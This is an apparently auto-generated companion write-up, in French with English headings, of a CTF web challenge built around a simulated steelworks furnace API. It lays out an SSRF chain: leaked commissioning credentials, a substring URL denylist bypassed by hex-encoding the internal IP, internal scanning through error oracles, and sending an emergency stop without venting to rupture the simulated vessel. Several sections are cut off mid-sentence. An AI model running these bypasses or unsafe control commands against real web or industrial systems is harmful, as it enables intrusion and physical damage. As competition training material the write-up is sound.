# Rhein-Vogt Steelworks - Writeup technique - battleCTF Qualifier 2026

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3C3E9146FF63D4F9`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/artifacts/RheinVogt_Steelworks_writeup_battleCTF2026.pdf
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/artifacts/RheinVogt_Steelworks_writeup_battleCTF2026.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Rhein-Vogt Steelworks est un challenge OT (Operational Technology) de la battleCTF Qualifier 2026, coté 142 points. La cible est le portail d'exploitation d'une aciérie fictive, publié sur le port 6002 d'un hôte unique. Derrière cette façade opère une automatisation industrielle miniature : une API de four (furnace) développée en Express/Node sur le port 4000, un conteneur portal et un proxy openresty, tous isolés sur un réseau Docker interne {target_ip}/24, invisibles depuis Internet. L'objectif affiché tient en une phrase : provoquer la rupture du creuset (vessel) et lire le flag que cette catastrophe révèle dans l'état du système. Champ Valeur Challenge Rhein-Vogt Steelworks (OT#003) - bat

## Concept

Rhein-Vogt Steelworks est un challenge OT (Operational Technology) de la battleCTF Qualifier 2026, coté 142 points. La cible est le portail d'exploitation d'une aciérie fictive, publié sur le port 6002 d'un hôte unique. Derrière cette façade opère une automatisation industrielle miniature : une API de four (furnace) développée en Express/Node sur le port 4000, un conteneur portal et un proxy openresty, tous isolés sur un réseau Docker interne {target_ip}/24, invisibles depuis Internet. L'objectif affiché tient en une phrase : provoquer la rupture du creuset (vessel) et lire le flag que cette catastrophe révèle dans l'état du système. Champ Valeur Challenge Rhein-Vogt Steelworks (OT#003) - bat

## Objective

Reproduce the documented solution for Rhein-Vogt Steelworks - Writeup technique - battleCTF Qualifier 2026 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Reconnaissance et identifiants de mise en service
- hexadécimal
- 3.1 Un filtre substring, pas un parseur
- {target_ip}/24

## Tools

python, docker

## Phases

### recon: 2. Reconnaissance et identifiants de mise en service

La surface externe est volontairement minuscule. La page d'accueil du portail ne propose qu'un formulaire de connexion, et un balayage des ports de l'hôte {target_ip} révèle peu de choses : SSH (22), une plage 5000-5011 qui héberge d'autres challenges, la série 6000-6002 dont la nôtre, et quelques ports 702x. Rien qui ressemble à une API industrielle exposée. La première brèche n'est donc pas technique mais organisationnelle : un document de mise en service oublié à la racine du serveur web.

**Expected:** == Commissioning - Rhein-Vogt Steelworks ==
Ticket: ORD-4471
Portal account (temporary - rotate after handover):
username: operator
password: <REDACTED_SECRET>
...
url = http://httpbin.org/get method = GET
-> 200 {"status": 200, "body": "{...réponse relayée...}"}
- node-fetch 1.0 côté serveur ; erreurs Node relayées telles quelles
(ECONNREFUSED, ETIMEDOUT, HPE_*...)
- la réponse interne inclut le statut ET le corps : un oracle complet
- Content-Type: application/json forcé ; pas de paramètre headers

### analysis: hexadécimal

Le premier tir de sonde vers le service interne se solde par un refus sec : le portail filtre les URLs. La comparaison des réponses pour différentes cibles révèle la nature exacte du filtre : une denylist de sous-chaînes appliquée sur l'URL entière - pas sur l'hôte, pas sur une structure parsée, mais sur la chaîne de caractères brute envoyée dans le formulaire. Les termes furnace, localhost, 127.0.0.1 et {target_ip} sont interdits, et le contrôle frappe même lorsqu'ils apparaissent dans le chemin

**Expected:** furnace
http://furnace:4000/status
...
localhost
http://localhost:4000
...
127.0.0.1
http://127.0.0.1:4000
...
{target_ip}
http://{target_ip}:80

### analysis: 3.1 Un filtre substring, pas un parseur

Ce type de filtre est une illusion de sécurité. Il ne parse pas l'URL, ne normalise pas l'hôte, et ne raisonne pas en destination : il cherche quatre mots dans une chaîne. Toute représentation de l'adresse qui n'épelle pas littéralement ces mots passe la barrière. L'IPv4 n'est après tout qu'un entier de 32 bits : {target_ip} vaut 0xAC190002 en hexadécimal, soit 2886799362 en décimal. node-fetch transmet ces formes exotiques à la couche réseau de Node, qui les normalise en {target_ip} avant de conn

Documented artifact:
POST /ops/test-sensor
url = http://0xac190002:4000/status # 0xAC190002 = {target_ip}
-> 200 {"status": 200,
"body": "{\"temperature\":1550,\"pressure\":92,
\"vented\":false,\"ruptured\":false}"}

### analysis: {target_ip}/24

Une fois le denylist neutralisé, l'outil SSRF devient un scanner réseau complet. Chaque requête retourne en quelques centaines de millisecondes la différence entre un hôte vivant (ECONNREFUSED sur un port fermé) et un hôte fantôme (ETIMEDOUT après timeout). En balayant les passerelles Docker usuelles 172.17 à 172.31 puis les hôtes .2 à .5 de chaque sous-réseau vivant, la topologie émerge en quelques dizaines de requêtes : un seul réseau actif, {target_ip}/24, peuplé de trois conteneurs. Hôte Port

Documented artifact:
GET http://0xac190002:4000/status
-> {"temperature":1550,"pressure":92,"vented":false,"ruptured":false}
POST http://0xac190002:4000/vent
-> {"ok":true,"pressure":35,"vented":true}

**Expected:** {target_ip}
4000
...
{target_ip}
3000
...
{target_ip}
80

### analysis: 5. Le piège - un état de four indexé par session

Pendant plusieurs heures, le challenge semble impossible. Après un POST /vent pourtant réussi - la réponse affiche bien pression 35 et vented:true - un GET /status immédiat renvoie l'état vierge : pression 92, vented:false. L'hypothèse d'une réinitialisation instantanée, le four qui se remet d'aplomb en moins d'une seconde, paraît confirmée par une étude minutée rigoureuse : vent à T0, puis sondes d'état à 0,6 s, 2 s, 5 s, 10 s, 30 s, 60 s, 120 s - toutes vierges, jusqu'à deux minutes après la v

**Expected:** T0.00 VENT : {"ok":true,"pressure":35,"vented":true}
T0.59 status : {"temperature":1550,"pressure":92,"vented":false,...}
T2.01 status : {...,"vented":false,...}
T5.14 status : {...,"vented":false,...}
T30.12 status : {...,"vented":false,...}
T120.09 status : {...,"vented":false,...}

### analysis: 6. Étape 3 - La quête du /emergency_stop

Restait à trouver le point de terminaison d'arrêt d'urgence. La furnace API ne documente rien : Cannot GET / ne liste aucune route, et les 404 d'Express ne distinguent pas une route existant en POST d'une route inexistante. Plusieurs centaines de noms candidats ont été sondés par OPTIONS, GET et POST : emergency-stop, emergencyStop, stop, shutdown, halt, abort, kill, panic, e-stop, estop, trip, melt-down, scaram - avec leurs déclinaisons de préfixes et de suffixes. Environ 350 chemins, tous en k

**Expected:** emergencySt
emergencyst
...
emergency-stop
emergency_stop
op
op
...
e-stop
e_stop
eStop
estop
...
interlockRe
interlockre
...
interlock-reset
interlock_reset
set
set

### flag_recovery: 7. Étape 4 - Rupture du creuset et lecture du flag

La dernière étape tient en trois requêtes dans une session unique. La logique métier du four est implacable et constitue le twist final du challenge : ventiler PUIS arrêter d'urgence produit un arrêt propre - Furnace stopped safely - sans aucun flag. C'est l'arrêt d'urgence SANS ventilation qui provoque la rupture du creuset, et c'est cette catastrophe qui révèle le flag dans l'état du système. Le challenge punit littéralement le respect de la procédure de sécurité : la récompense est l'écart au

**Expected:** # 1) état initial du creuset
GET http://0xac190002:4000/status
{"temperature":1550,"pressure":92,
"vented":false,"ruptured":false}
# 2) arrêt d'urgence SANS ventilation prealable
POST http://0xac190002:4000/emergency_stop
{"ok":false,"catastrophic":true,
"message":"vessel ruptured"}
# 3) relecture de l'état, même session : la rupture révèle le flag
GET http://0xac190002:4000/status
{"temperature":1550,"pressure":92,
"vented":false,"ruptured":true, ...}
-> <REDACTED_FLAG>

### analysis: 8.1 Quatre leçons transposables

• Denylist substring = bypass par représentation. Un filtre qui cherche des mots dans une chaîne ne raisonne pas en destination : l'IPv4 étant un entier de 32 bits, les formes décimale et hexadécimale (0xac190002) contourment la liste tout en résolvant vers l'adresse cible. • Rate-limit par session = rotation. Un compteur indexé par cookie se vide en réauthentifiant chaque requête ; identifier la clé d'indexation d'un mécanisme de limite est toujours la première étape de son contournement. battl

**Expected:** ot3_phase2.py ... ot3_phase21.py
...
ot3_net_phase2.json /
...
ot3_subnets.json
...
ot3_furnace_routes.json /
...
ot3_furnace_paths.json
...
OT3_FLAG.txt
...
cover.html / diagram.html /
...
generate_body.py

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/artifacts/RheinVogt_Steelworks_writeup_battleCTF2026.pdf`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/artifacts/RheinVogt_Steelworks_writeup_battleCTF2026.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
